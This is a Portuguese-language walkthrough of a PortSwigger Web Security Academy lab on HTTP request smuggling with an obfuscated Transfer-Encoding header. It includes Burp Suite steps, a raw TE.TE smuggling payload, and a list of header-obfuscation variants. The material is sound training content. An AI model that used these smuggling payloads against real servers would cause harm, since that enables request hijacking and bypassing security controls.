# Lab 03 — HTTP request smuggling, obfuscating the TE header

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/request-smuggling/lab-obfuscating-te-header  
**Categoria:** HTTP Request Smuggling

## Objetivo
Fazer o back-end processar `GPOST` usando um header `Transfer-Encoding` ofuscado (TE.TE com comportamento resultante equivalente a TE.CL).

## Vulnerabilidade
**TE.TE**: Ambos os servidores suportam `Transfer-Encoding`, mas um pode ser induzido a **ignorar** o header através de ofuscação. Neste lab, o back-end ignora `Transfer-encoding: cow` (inválido) e cai para o `Content-Length`, resultando em comportamento TE.CL.

## Configuração do Burp Suite
- Desmarque "Update Content-Length" no Repeater
- Protocolo: HTTP/1

## Passos para resolver
1. Desmarque "Update Content-Length" no Burp Repeater
2. Cole o payload abaixo (com dois headers Transfer-Encoding)
3. Envie **duas vezes** em sequência
4. Se não funcionar com `cow`, tente as variações de ofuscação listadas abaixo
5. A segunda resposta com "Unrecognized method GPOST" confirma o lab resolvido

## Payload HTTP Raw
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

## Variações de ofuscação para testar
```http
Transfer-Encoding: xchunked
```
```http
Transfer-Encoding : chunked
```
```http
Transfer-Encoding: chunked
Transfer-Encoding: x
```
```http
 Transfer-Encoding: chunked
```
*(espaço antes do header name)*

## Por que funciona
- **Front-end:** processa `Transfer-Encoding: chunked` normalmente (encaminha tudo)
- **Back-end:** encontra `Transfer-encoding: cow` inválido, ignora o TE, usa `Content-Length: 4`
- Comportamento resultante é idêntico ao TE.CL: o back-end lê apenas 4 bytes, o restante fica no socket
- A requisição smugglada (`GPOST...`) é prefixada à próxima requisição legítima

A chave está em encontrar qual variante de ofuscação o back-end específico do lab irá ignorar. O front-end processa o TE válido; o back-end, confuso com o TE inválido, recorre ao Content-Length.
